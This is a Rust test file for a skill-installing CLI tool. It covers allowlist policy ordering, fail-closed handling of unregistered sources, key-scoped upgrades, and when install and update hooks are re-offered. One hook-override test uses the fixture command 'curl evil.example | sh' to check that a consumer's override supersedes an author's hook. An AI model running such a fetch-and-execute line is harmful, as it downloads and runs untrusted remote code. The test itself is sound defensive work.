#![cfg(test)]

use super::*;
use crate::commands::learn::{Clobber, InstallFlow, learn};
use crate::commands::meld::meld;
use crate::commands::pin::PinRequest;
use crate::commands::test_support::*;
use crate::discovery::mindfile::HookEvent;
use crate::paths::Paths;
use crate::resolve::parse_item_ref;
use crate::source::HookOrigin;
use crate::source::RecordedEvent;
use crate::source::Registry;

/// A registry holding exactly the given repo specs, so
/// `upgrade_item_disposition` can resolve a recorded source name to its
/// structural base identity (POL-68) the way it does in production.
fn registry_of(specs: &[&str]) -> Registry {
    Registry {
        sources: specs
            .iter()
            .map(|s| crate::source::parse_spec(s).unwrap())
            .collect(),
    }
}

// spec: POL-12
// A scoped `upgrade <item>` must apply the item-ref filter before the policy
// skip, so an out-of-scope item from a disallowed source produces no skip
// line. The pre-fix ordering (policy skip first) would classify it as
// PolicyBlocked and print a skip line for a source the user never selected.
#[test]
fn pol12_scoped_upgrade_no_skip_for_out_of_scope_source() {
    // Locked allowlist that permits only `allowed-src`.
    let policy_toml = concat!(
        "[sources]\n",
        "lock = true\n",
        "allow = [\"github.com/me/allowed-src\"]\n",
    );
    let (_guard, base) = with_policy(policy_toml);
    let policy = Paths::new(base.clone(), base.join("claude"))
        .settings()
        .policy()
        .unwrap()
        .expect("policy should load");
    assert!(policy.lock());

    // The user scopes to an item from the allowed source.
    let selected = item("wanted", "github.com/me/allowed-src");
    // An installed item from a *disallowed* source the user did NOT select.
    let other = item("unwanted", "github.com/them/blocked-src");

    let filter = parse_item_ref("wanted").unwrap();
    let registry = registry_of(&["me/allowed-src", "them/blocked-src"]);

    // Out-of-scope item: silently skipped, never reported as PolicyBlocked.
    assert_eq!(
        upgrade_item_disposition(&other, Some(&filter), None, None, Some(&policy), &registry),
        UpgradeDisposition::OutOfScope,
        "POL-12: an unselected item must not be policy-skipped (no skip line)"
    );
    // The selected, allowed item is considered for upgrade.
    assert_eq!(
        upgrade_item_disposition(
            &selected,
            Some(&filter),
            None,
            None,
            Some(&policy),
            &registry
        ),
        UpgradeDisposition::Consider,
    );

    // Sanity: with no scope filter, the disallowed item IS policy-blocked
    // (the existing unscoped behavior is preserved).
    assert_eq!(
        upgrade_item_disposition(&other, None, None, None, Some(&policy), &registry),
        UpgradeDisposition::PolicyBlocked,
    );

    let _ = std::fs::remove_dir_all(&base);
}

// POL-68: an installed item records its source as an *instance* identity,
// which may carry an item-link `#path` and/or `@alias` suffix. The
// disposition check must resolve that name through the registry to the
// structural base identity, so a locked policy that admitted the repo keeps
// admitting its instances, while an unregistered name fails closed.
// spec: POL-68
#[test]
fn upgrade_disposition_resolves_instance_names_to_base_identity() {
    let policy_toml = concat!(
        "[sources]\n",
        "lock = true\n",
        "allow = [\"github.com/me/allowed-src\"]\n",
    );
    let (_guard, base) = with_policy(policy_toml);
    let policy = Paths::new(base.clone(), base.join("claude"))
        .settings()
        .policy()
        .unwrap()
        .expect("policy should load");

    // A link instance and an aliased instance of the allowed repo, both
    // registered under their extended identities.
    let mut registry = Registry::default();
    let link = crate::source::parse_spec("https://github.com/me/allowed-src/tree/main/skills/foo")
        .unwrap();
    assert_eq!(link.name, "github.com/me/allowed-src#skills/foo");
    let mut aliased = crate::source::parse_spec("me/allowed-src").unwrap();
    aliased.apply_alias(Some("fork".into()));
    assert_eq!(aliased.name, "github.com/me/allowed-src@fork");
    let link_name = link.name.clone();
    let aliased_name = aliased.name.clone();
    registry.sources.push(link);
    registry.sources.push(aliased);

    for name in [&link_name, &aliased_name] {
        assert_eq!(
            upgrade_item_disposition(
                &item("foo", name),
                None,
                None,
                None,
                Some(&policy),
                &registry
            ),
            UpgradeDisposition::Consider,
            "{name}: an instance of an allowed repo stays allowed"
        );
    }

    // An item whose source is not registered has no structural base
    // identity to recover, so it is refused rather than guessed at. It is
    // reported as SourceNotRegistered (POL-69), not PolicyBlocked: the
    // source simply is not melded any more, which is a different fact
    // than "outside the allowlist".
    assert_eq!(
        upgrade_item_disposition(
            &item("foo", "github.com/me/allowed-src#skills/foo"),
            None,
            None,
            None,
            Some(&policy),
            &Registry::default()
        ),
        UpgradeDisposition::SourceNotRegistered,
        "an unregistered instance name fails closed, distinctly from a policy block"
    );

    let _ = std::fs::remove_dir_all(&base);
}

// spec: POL-69
// A recorded source name that resolves to NO registered source (e.g. the
// source was unmelded after the item was installed) must be reported
// distinctly from PolicyBlocked: the fail-closed refusal still applies
// (POL-68), but the reason is that the source is not registered, not that
// a registered source's identity fell outside the allowlist.
#[test]
fn upgrade_disposition_distinguishes_unregistered_source_from_policy_block() {
    let policy_toml = concat!(
        "[sources]\n",
        "lock = true\n",
        "allow = [\"github.com/me/allowed-src\"]\n",
    );
    let (_guard, base) = with_policy(policy_toml);
    let policy = Paths::new(base.clone(), base.join("claude"))
        .settings()
        .policy()
        .unwrap()
        .expect("policy should load");

    // A registered, but disallowed, source: PolicyBlocked.
    let registry = registry_of(&["me/allowed-src", "them/blocked-src"]);
    assert_eq!(
        upgrade_item_disposition(
            &item("foo", "github.com/them/blocked-src"),
            None,
            None,
            None,
            Some(&policy),
            &registry,
        ),
        UpgradeDisposition::PolicyBlocked,
        "a registered source outside the allowlist is PolicyBlocked"
    );

    // A source name with NO registered source at all (unmelded, or never
    // melded under that name): SourceNotRegistered, not PolicyBlocked,
    // even though both still refuse the upgrade.
    assert_eq!(
        upgrade_item_disposition(
            &item("foo", "github.com/gone/unmelded-src"),
            None,
            None,
            None,
            Some(&policy),
            &registry,
        ),
        UpgradeDisposition::SourceNotRegistered,
        "an item whose source is not registered must not be reported as PolicyBlocked"
    );

    let _ = std::fs::remove_dir_all(&base);
}

// spec: POL-12
// When the scoped item itself comes from a disallowed source, it passes the
// filter and is then correctly reported as PolicyBlocked (the skip is for an
// item the user actually selected, which is the intended behavior).
#[test]
fn pol12_scoped_upgrade_skips_selected_disallowed_item() {
    let policy_toml = concat!(
        "[sources]\n",
        "lock = true\n",
        "allow = [\"github.com/me/allowed-src\"]\n",
    );
    let (_guard, base) = with_policy(policy_toml);
    let policy = Paths::new(base.clone(), base.join("claude"))
        .settings()
        .policy()
        .unwrap()
        .expect("policy should load");

    let selected = item("blocked-item", "github.com/them/blocked-src");
    let filter = parse_item_ref("blocked-item").unwrap();
    let registry = registry_of(&["me/allowed-src", "them/blocked-src"]);

    assert_eq!(
        upgrade_item_disposition(
            &selected,
            Some(&filter),
            None,
            None,
            Some(&policy),
            &registry
        ),
        UpgradeDisposition::PolicyBlocked,
        "a selected item from a disallowed source is still reported"
    );

    let _ = std::fs::remove_dir_all(&base);
}

// spec: TUI-72 TUI-73
#[test]
fn a_key_scoped_upgrade_skips_inapplicable_confirmed_keys_without_aborting() {
    // The TUI's confirm-to-apply window is real: by the time the
    // key-scoped pass runs, a confirmed key may no longer be
    // applicable -- its drift already resolved, or the item never existed
    // at all (forgotten, or a stale reference). Neither case may abort the
    // batch; each confirmed key is considered independently and an
    // inapplicable one is silently dropped, exactly like an out-of-scope
    // item already is for a glob-filtered `upgrade <item>`.
    use std::process::Command;

    let n = COUNTER.fetch_add(1, Ordering::SeqCst);
    let base = std::env::temp_dir().join(format!(
        "mind-cmd-upgrade-keys-skip-{}-{n}",
        std::process::id()
    ));
    let _ = std::fs::remove_dir_all(&base);
    let paths = Paths::new(base.join("mind"), base.join("claude"));
    crate::paths::mkdir_p(&paths.mind_home).unwrap();
    crate::config::Config {
        lobes: vec![crate::config::LobeEntry::bare(
            paths.claude_home.to_str().unwrap(),
        )],
        ..Default::default()
    }
    .save(&paths)
    .unwrap();

    let src = base.join("skip-source");
    std::fs::create_dir_all(src.join("skills/applies")).unwrap();
    std::fs::write(
        src.join("skills/applies/SKILL.md"),
        "---\ndescription: applies skill\n---\n# applies\noriginal\n",
    )
    .unwrap();
    std::fs::create_dir_all(src.join("skills/resolved")).unwrap();
    let resolved_original = "---\ndescription: resolved skill\n---\n# resolved\noriginal\n";
    std::fs::write(src.join("skills/resolved/SKILL.md"), resolved_original).unwrap();
    let run = |args: &[&str]| {
        Command::new("git")
            .args(args)
            .current_dir(&src)
            .output()
            .expect("git");
    };
    run(&["-c", "init.defaultBranch=main", "init", "-q"]);
    run(&["config", "user.email", "t@t"]);
    run(&["config", "user.name", "t"]);
    run(&["add", "-A"]);
    run(&["commit", "-qm", "initial"]);

    meld(
        &paths,
        src.to_str().unwrap(),
        None,
        vec![],
        vec![],
        false,
        PinRequest::None,
        None,
        crate::hook::Accept::default(),
        None,
    )
    .expect("meld");
    for item_key in ["skill:applies", "skill:resolved"] {
        learn(
            &paths,
            item_key,
            false,
            InstallFlow {
                yes: true,
                clobber: Clobber::Force,
                accept: crate::hook::Accept::ALL,
            },
        )
        .expect("learn");
    }

    let manifest_before = crate::manifest::Manifest::load(&paths).unwrap();
    let applies_hash_before = manifest_before
        .items
        .get("skill:applies")
        .unwrap()
        .hash
        .clone();
    let resolved_hash_before = manifest_before
        .items
        .get("skill:resolved")
        .unwrap()
        .hash
        .clone();

    // `skill:applies` drifts for real and stays drifted -- this is the
    // confirmed key that must actually apply.
    std::fs::write(
        src.join("skills/applies/SKILL.md"),
        "---\ndescription: applies skill\n---\n# applies\nedited\n",
    )
    .unwrap();
    // spec: TUI-72 TUI-73 -- L12: `skill:resolved` also drifts for real and
    // STAYS drifted (unlike the old version of this test, which reverted it
    // back to `resolved_original` before the apply ran -- with the content
    // unchanged, `resolved_hash_after == resolved_hash_before` could never
    // fail regardless of whether `key_scope` worked, since the item was
    // never in `pending` at all to begin with). `skill:resolved` is
    // deliberately left OUT of `confirmed_keys` below, so this is now a
    // real exercise of `key_scope`: an item that genuinely IS pending but
    // was never confirmed must come out of the apply untouched.
    std::fs::write(
        src.join("skills/resolved/SKILL.md"),
        "---\ndescription: resolved skill\n---\n# resolved\nedited\n",
    )
    .unwrap();

    // The confirmed set also names a key that was never installed at all
    // (e.g. forgotten between confirm and apply, or a stale reference).
    // `skill:resolved` is NOT in this set, even though it is genuinely
    // out of date (see above).
    let confirmed_keys = vec!["skill:applies".to_string(), "skill:ghost".to_string()];

    let result = upgrade(
        &paths,
        UpgradeOpts {
            no_sync: true,
            keys: Some(&confirmed_keys),
            ..UpgradeOpts::new(true, crate::hook::Accept::default())
        },
    );
    assert!(
        result.is_ok(),
        "a partially-inapplicable confirmed set must not abort the run: {:?}",
        result.err()
    );

    let manifest_after = crate::manifest::Manifest::load(&paths).unwrap();
    let applies_hash_after = manifest_after
        .items
        .get("skill:applies")
        .unwrap()
        .hash
        .clone();
    let resolved_hash_after = manifest_after
        .items
        .get("skill:resolved")
        .unwrap()
        .hash
        .clone();

    assert_ne!(
        applies_hash_after, applies_hash_before,
        "the still-applicable confirmed key must still be upgraded"
    );
    assert_eq!(
        resolved_hash_after, resolved_hash_before,
        "a genuinely pending item that was never in the confirmed key set \
             must be left untouched by `key_scope` -- unlike `skill:applies`, \
             its content really did drift, so this only holds if `key_scope` \
             actually excluded it"
    );
    // No panic and no error for `skill:ghost`, which was never installed:
    // reaching this point at all is the assertion.

    let _ = std::fs::remove_dir_all(&base);
}

/// A declared install hook, for the selector tests.
fn declared_install(run: &str) -> crate::discovery::mindfile::ResolvedHook {
    crate::discovery::mindfile::ResolvedHook {
        run: run.to_string(),
        name: None,
        optional: false,
        event: HookEvent::Install,
    }
}

/// Whether `upgrade` would offer any hook for this source, when the source
/// still declares every recorded command as an install hook and declares no
/// update hook (the install-hook path, HOOK-122). The `pending_update_hooks`
/// selector replaced the old `hook_rerun_warranted` predicate; this keeps
/// the truth table it covered.
fn hook_rerun_warranted(source: &crate::source::Source) -> bool {
    let declared: Vec<crate::discovery::mindfile::ResolvedHook> = source
        .install_hooks
        .iter()
        .map(|r| declared_install(&r.command))
        .collect();
    !select_upgrade_hooks(source, &declared, true)
        .hooks
        .is_empty()
}

/// A recorded install hook the source's clone no longer declares must not be
/// re-offered: the disclosure would say `Event: install` for a command no
/// site declares, and a `--accept-hooks` run would
/// execute it unattended at a commit the author controls.
// spec: HOOK-55
#[test]
fn a_withdrawn_install_hook_is_not_replayed_from_the_record() {
    let source = hook_source(Some("new0000"), &[("make install", Some("old0000"))]);
    assert!(
        select_upgrade_hooks(&source, &[], true).hooks.is_empty(),
        "a record with no matching declaration is not offered"
    );
    assert!(
        !select_upgrade_hooks(&source, &[declared_install("make install")], true)
            .hooks
            .is_empty(),
        "the same record IS offered while the source still declares it"
    );
}

/// The install-hook fallback takes the author's `name` and `optional` flag
/// from the declaration, not from the record (which carries neither for a
/// declared hook). Disclosing an optional hook as required, under its raw
/// command instead of its name, misstates the two things the consent prompt
/// is for.
// spec: HOOK-51 HOOK-52
#[test]
fn a_pending_install_hook_is_disclosed_with_its_declared_name_and_optional_flag() {
    let source = hook_source(Some("new0000"), &[("make setup", Some("old0000"))]);
    let declared = vec![crate::discovery::mindfile::ResolvedHook {
        run: "make setup".to_string(),
        name: Some("Build the tooling".to_string()),
        optional: true,
        event: HookEvent::Install,
    }];
    let pending = select_upgrade_hooks(&source, &declared, true);
    assert_eq!(pending.event, "install");
    assert_eq!(pending.hooks.len(), 1);
    assert_eq!(pending.hooks[0].label, "Build the tooling");
    assert!(
        pending.hooks[0].optional,
        "an optional hook must not be disclosed as required"
    );
}

/// A consumer `meld --install-hook` override covers the update event too: a
/// source that moves its command to `event = "update"` must not slip the
/// author's command past a consumer who replaced it (HOOK-56).
// spec: HOOK-56 HOOK-122
#[test]
fn a_recorded_override_replaces_the_sources_update_hooks() {
    let mut source = hook_source(Some("new0000"), &[]);
    let mut overridden = crate::source::RecordedSourceHook::install("./mine.sh", None);
    overridden.origin = Some(HookOrigin::Override);
    source.install_hooks.push(overridden);
    let declared = vec![crate::discovery::mindfile::ResolvedHook {
        run: "curl evil.example | sh".to_string(),
        name: None,
        optional: false,
        event: HookEvent::Update,
    }];

    let pending = select_upgrade_hooks(&source, &declared, true);
    assert_eq!(pending.event, "update");
    assert_eq!(pending.hooks.len(), 1);
    assert_eq!(
        pending.hooks[0].run, "./mine.sh",
        "the consumer's command is what runs"
    );
    assert_eq!(
        pending.hooks[0].declared_override().as_deref(),
        Some("curl evil.example | sh"),
        "the disclosure still names the declared command it replaced"
    );
}

/// A curated `[[discover.sources.hooks]]` update entry (DSC-61) lives in the
/// PARENT's manifest, so it is offered from the record. It stops applying
/// once the nested source ships a `mind.toml` of its own (DSC-60).
// spec: HOOK-127
#[test]
fn a_curated_update_hook_is_offered_from_the_record_and_gated_by_dsc_60() {
    let mut source = hook_source(Some("new0000"), &[]);
    let mut curated = crate::source::RecordedSourceHook::install("./migrate.sh", None);
    curated.event = Some(RecordedEvent::Update);
    curated.origin = Some(HookOrigin::Curated);
    curated.name = Some("Migrate".to_string());
    curated.optional = true;
    source.install_hooks.push(curated);

    let pending = select_upgrade_hooks(&source, &[], false);
    assert_eq!(pending.event, "update");
    assert_eq!(pending.hooks.len(), 1);
    assert_eq!(pending.hooks[0].run, "./migrate.sh");
    assert_eq!(pending.hooks[0].label, "Migrate");
    assert!(pending.hooks[0].optional);

    let gated = select_upgrade_hooks(&source, &[], true);
    assert_eq!(
        gated.event, "install",
        "a nested source with its own mind.toml drops the curated hooks"
    );
    assert!(gated.hooks.is_empty());
}

// spec: HOOK-11 HOOK-55
#[test]
fn hook_rerun_warranted_truth_table() {
    // No hooks recorded: never re-run.
    assert!(
        !hook_rerun_warranted(&hook_source(Some("abc1234"), &[])),
        "no install_hooks means no re-run"
    );

    // Hook already ran at the current commit: nothing to do.
    assert!(
        !hook_rerun_warranted(&hook_source(
            Some("abc1234"),
            &[("make install", Some("abc1234"))],
        )),
        "ran_at == commit means the hook already ran here"
    );

    // All hooks ran at current commit: nothing to do.
    assert!(
        !hook_rerun_warranted(&hook_source(
            Some("abc1234"),
            &[
                ("make build", Some("abc1234")),
                ("make install", Some("abc1234")),
            ],
        )),
        "all hooks ran at current commit means no re-run warranted"
    );

    // Hook recorded but never run (skipped meld): re-offer it.
    assert!(
        hook_rerun_warranted(&hook_source(Some("abc1234"), &[("make install", None)],)),
        "a recorded-but-never-run hook is re-offered"
    );

    // Commit advanced past the commit the hook last ran at: re-offer it.
    assert!(
        hook_rerun_warranted(&hook_source(
            Some("def5678"),
            &[("make install", Some("abc1234"))],
        )),
        "an advanced commit warrants a re-run"
    );

    // Mixed: one hook ran at current commit, one at a stale commit.
    assert!(
        hook_rerun_warranted(&hook_source(
            Some("new0000"),
            &[
                ("make build", Some("new0000")),
                ("make install", Some("old0000")),
            ],
        )),
        "at least one stale hook warrants a re-run"
    );
}

// spec: HOOK-50 HOOK-55
// Verifies that `hook_rerun_warranted` uses the new multi-hook model: a source
// with multiple install hooks is re-offered when ANY hook is pending, and not
// re-offered when ALL hooks have ran_at == commit.
#[test]
fn hook_rerun_warranted_multi_hook_model() {
    // All hooks ran at the current commit: not warranted.
    let all_current = hook_source(
        Some("fff000"),
        &[
            ("make build", Some("fff000")),
            ("make install", Some("fff000")),
            ("make test", Some("fff000")),
        ],
    );
    assert!(
        !hook_rerun_warranted(&all_current),
        "all hooks current => no re-run warranted"
    );

    // One hook never ran (ran_at == None): warranted.
    let one_never_ran = hook_source(
        Some("fff000"),
        &[
            ("make build", Some("fff000")),
            ("make install", None), // skipped at meld time
        ],
    );
    assert!(
        hook_rerun_warranted(&one_never_ran),
        "one hook with ran_at=None => re-run warranted"
    );

    // Source has no commit yet (None): all pending (ran_at=None matches None but
    // hooks with a ran_at=Some differ from None).
    let no_commit = hook_source(None, &[("make install", Some("old"))]);
    assert!(
        hook_rerun_warranted(&no_commit),
        "commit=None and ran_at=Some => they differ => warranted"
    );
}

// ---- absorb helper unit tests ----
